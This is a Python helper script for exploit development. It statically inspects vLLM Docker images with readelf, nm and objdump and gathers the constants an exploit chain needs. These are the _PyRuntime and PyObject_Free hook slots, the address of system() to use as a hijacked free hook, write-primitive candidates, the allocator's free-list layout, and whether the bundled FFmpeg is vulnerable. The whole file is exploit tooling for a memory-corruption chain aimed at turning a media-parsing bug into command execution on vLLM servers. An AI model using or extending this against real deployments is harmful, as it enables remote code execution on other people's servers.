#!/usr/bin/env python3
"""Derive the constants the tenc/senc chain needs from a vLLM image, statically.

Read-only: runs readelf/nm/objdump inside the image, never starts the server.

Usage:
    python3 offsets.py vllm/vllm-openai-cpu:v0.35.0
    python3 offsets.py vllm/vllm-openai:latest --platform linux/amd64

Prints, for the interpreter the server actually runs:
  * ELF type (ET_EXEC => fixed load address, ET_DYN => base randomized)
  * _PyRuntime address (or module offset when PIE)
  * the two _PyRuntime fields PyObject_Free dereferences:
        ctx slot   (rdi source = the string passed to the free hook)
        free slot  (the indirect call target)
  * system() address usable as the free hook
  * A0 = _PyRuntime.mem.ctx and the mem/obj allocator hooks (MEM_*) around it
  * X1/W1 candidates: .data qwords pointing at a zero .bss qword
  * allocator in use (tcmalloc vs glibc) -- decides the free-list geometry
  * cv2 / bundled FFmpeg version -- decides whether the bug is present
"""
import subprocess
import sys
import re

ROW = "{:<28} {}"


def sh(image, platform, script):
    cmd = ["docker", "run", "--rm", "--platform", platform,
           "--entrypoint", "/bin/sh", image, "-c", script]
    r = subprocess.run(cmd, capture_output=True, text=True, timeout=900)
    return r.stdout + r.stderr


PROBE = r"""
PY=/opt/venv/bin/python3; [ -x "$PY" ] || PY=$(command -v python3); REAL=$(readlink -f "$PY")
echo "PY=$PY"
echo "REAL=$REAL"
echo "TYPE=$(readelf -h "$REAL" 2>/dev/null | awk -F: '/Type:/{print $2}')"
echo "ENTRY=$(readelf -h "$REAL" 2>/dev/null | awk '/Entry point/{print $4}')"
echo "PRELOAD=$LD_PRELOAD"
echo "LDTM=$(ldd "$REAL" 2>/dev/null | grep -c tcmalloc)"
echo "LIBPY=$(ldd "$REAL" 2>/dev/null | grep -o 'libpython[^ ]*' | head -1)"
echo "PYVER=$("$PY" -c 'import sys;print(sys.version.split()[0])' 2>/dev/null)"
echo "CV2=$("$PY" -c 'import cv2;print(cv2.__version__)' 2>&1 | tail -1)"
echo "FFMPEG_LIB=$(find /opt/venv /usr/lib /usr/local/lib -name 'libavformat*' 2>/dev/null | head -2 | tr '\n' ' ')"
echo "---SYMS"
nm -n "$REAL" 2>/dev/null | grep -E ' (_PyRuntime|PyObject_Free)$'
if [ -n "$LIBPY" ]; then
  echo "---LIBSYMS"
  for f in $(ldd "$REAL" 2>/dev/null | awk '/libpython/{print $3}'); do
    nm -D -n "$f" 2>/dev/null | grep -E ' (_PyRuntime| system@|PyObject_Free$)'
  done
fi
echo "---SYSTEM"
nm -n "$REAL" 2>/dev/null | grep -E ' system(@|$)' | head -3
objdump -d "$REAL" 2>/dev/null | grep -m2 -E '^[0-9a-f]+ <system(@plt)?>:'
if [ -n "$LIBPY" ]; then
  for f in $(ldd "$REAL" 2>/dev/null | awk '/libpython/{print $3}'); do
    nm -D -n "$f" 2>/dev/null | grep -E ' (system@|PyObject_Free$)' | head -2
  done
fi
echo "---DISPATCH"
objdump -d --disassemble=PyObject_Free "$REAL" 2>/dev/null | head -40
"""


PYPROBE = r"""
cat > /tmp/_hooks.py <<'PYEOF'
import subprocess, os, re, struct, sys
py = os.path.realpath(sys.executable)
d = open(py, 'rb').read()
out = subprocess.check_output(['readelf', '-S', '-W', py], text=True)
secs = []
for line in out.splitlines():
    m = re.match(r'\s*\[\s*\d+\]\s+(\S+)\s+(\S+)\s+([0-9a-f]+)\s+([0-9a-f]+)\s+([0-9a-f]+)\s+\S*\s*(\S*)\s', line)
    if m:
        secs.append((m.group(1), int(m.group(3), 16), int(m.group(4), 16), int(m.group(5), 16), m.group(6)))
def rd(va, n=8):
    for name, a, o, s, fl in secs:
        if a <= va and va + n <= a + s:
            return d[o + (va - a):o + (va - a) + n]
    return None
ctx = int(sys.argv[1], 0); free = int(sys.argv[2], 0)
a0 = ctx - 0x28
print('A0=%#x' % a0)
names = ['mem.ctx','mem.malloc','mem.calloc','mem.realloc','mem.free',
         'obj.ctx','obj.malloc','obj.calloc','obj.realloc','obj.free']
for i, n in enumerate(names):
    b = rd(a0 + 8 * i, 8)
    if b:
        print('%s=%#x' % (n, struct.unpack('<Q', b)[0]))
byname = {s[0]: s for s in secs}
bss = [(s[1], s[1] + s[3]) for s in secs if s[0] == '.bss']
for sname in ('.data',):
    if sname not in byname:
        continue
    _, sa, so, ss, _ = byname[sname]
    data = d[so:so + ss]
    cnt = 0
    for i in range(0, len(data) - 7, 8):
        v = struct.unpack('<Q', data[i:i + 8])[0]
        if any(lo <= v < hi for lo, hi in bss) and rd(v, 8) == b'\x00' * 8:
            print('X1=%#x W1=%#x' % (sa + i, v))
            cnt += 1
            if cnt >= 8:
                break
PYEOF
PY=/opt/venv/bin/python3; [ -x "$PY" ] || PY=$(command -v python3)
"$PY" /tmp/_hooks.py __CTX__ __FREE__
"""

def parse(sym_name, text):
    m = re.search(r"^([0-9a-f]+)\s+\S+\s+" + sym_name + r"$", text, re.M)
    return int(m.group(1), 16) if m else None


def parse_dispatch(dis):
    """Resolve the two operands PyObject_Free dereferences.

    objdump prints the resolved target as a trailing comment (`# 136b018
    <_PyRuntime+0xb0>`), which works for both Intel and AT&T syntax.
    """
    ctx = free = None
    for line in dis.splitlines():
        m = re.search(r"#\s*([0-9a-f]+)\s+<", line)
        if not m:
            continue
        target = int(m.group(1), 16)
        insn = line.split("#")[0]
        if re.search(r"\bmov\b", insn) and re.search(r"(%rdi|\brdi,)", insn):
            ctx = target
        elif re.search(r"\bjmp\b", insn) and "*" in insn:
            free = target
    return ctx, free


def main():
    image = sys.argv[1]
    platform = "linux/amd64"
    if "--platform" in sys.argv:
        platform = sys.argv[sys.argv.index("--platform") + 1]
    out = sh(image, platform, PROBE)

    real = re.search(r"^REAL=(.+)$", out, re.M).group(1).strip()
    etype = re.search(r"^TYPE=(.+)$", out, re.M).group(1).strip()
    pie = "DYN" in etype
    preload = re.search(r"^PRELOAD=(.*)$", out, re.M).group(1).strip()

    print(ROW.format("image", image))
    print(ROW.format("interpreter", real))
    print(ROW.format("ELF", etype))
    print(ROW.format("load address", "randomized (need base/leak)" if pie else "fixed (ET_EXEC)"))
    print(ROW.format("LD_PRELOAD", preload or "-"))
    print(ROW.format("python", re.search(r"^PYVER=(.*)$", out, re.M).group(1).strip()))
    print(ROW.format("cv2", re.search(r"^CV2=(.*)$", out, re.M).group(1).strip()))
    print(ROW.format("bundled libavformat", re.search(r"^FFMPEG_LIB=(.*)$", out, re.M).group(1).strip()))
    alloc = "tcmalloc" if "tcmalloc" in preload.lower() else "glibc"
    print(ROW.format("allocator", alloc + ("  (free lists: in-object link, class-sized)" if alloc == "tcmalloc"
                                            else "  (free lists: tcache, safe-linked, 7/class by default)")))

    syms = out.split("---SYMS", 1)[1]
    runtime = parse("_PyRuntime", syms)
    system = None
    m = re.search(r"^([0-9a-f]+) <system(@plt)?>:", out, re.M)
    if m:
        system = int(m.group(1), 16)
    if system is None:
        m = re.search(r"^([0-9a-f]+)\s+\S+\s+system@",
                      out.split("---SYSTEM", 1)[1], re.M)
        if m:
            system = int(m.group(1), 16)

    ctx, freeslot = parse_dispatch(out.split("---DISPATCH", 1)[1])

    if runtime is None:
        print("\n_PyRuntime not found in the executable -- it lives in libpython.")
        libsyms = out.split("---LIBSYMS", 1)[-1].split("---SYSTEM")[0]
        rm = parse("_PyRuntime", libsyms)
        if rm is not None:
            print(ROW.format("_PyRuntime (libpy offset)", hex(rm)))
            if ctx:
                print(ROW.format("ctx slot (offset)", hex(ctx - rm + rm) if not pie else hex(ctx - rm)))
    else:
        print(ROW.format("_PyRuntime", hex(runtime)))

    if ctx and freeslot:
        if runtime and not pie:
            print(ROW.format("ctx slot", hex(ctx)))
            print(ROW.format("free slot", hex(freeslot)))
            print(ROW.format("ctx - _PyRuntime", hex(ctx - runtime)))
            print(ROW.format("free - _PyRuntime", hex(freeslot - runtime)))
        else:
            print(ROW.format("ctx/free slot", "module-relative; add the libpython base"))

    if system is not None:
        print(ROW.format("system (free hook)", hex(system) + ("" if not pie or not runtime else " (module offset)")))

    if ctx and freeslot and runtime and not pie:
        hout = sh(image, platform, PYPROBE.replace("__CTX__", hex(ctx)).replace("__FREE__", hex(freeslot)))
        vals = {}
        for line in hout.splitlines():
            mm = re.match(r"^([A-Za-z0-9_.]+)=(0x[0-9a-f]+)$", line.strip())
            if mm:
                vals[mm.group(1)] = int(mm.group(2), 16)
        if "A0" in vals:
            print(ROW.format("A0 (mem.ctx)", hex(vals["A0"])))
        for k in ("mem.malloc", "mem.calloc", "mem.realloc", "mem.free"):
            if k in vals:
                print(ROW.format(k, hex(vals[k])))
        cands = re.findall(r"^X1=(0x[0-9a-f]+) W1=(0x[0-9a-f]+)$", hout, re.M)
        for x, w in cands[:4]:
            print(ROW.format("X1/W1 candidate", "%s -> %s" % (x, w)))
    print("\n--- raw PyObject_Free ---")
    print(out.split("---DISPATCH", 1)[1].strip()[:1200])


if __name__ == "__main__":
    main()
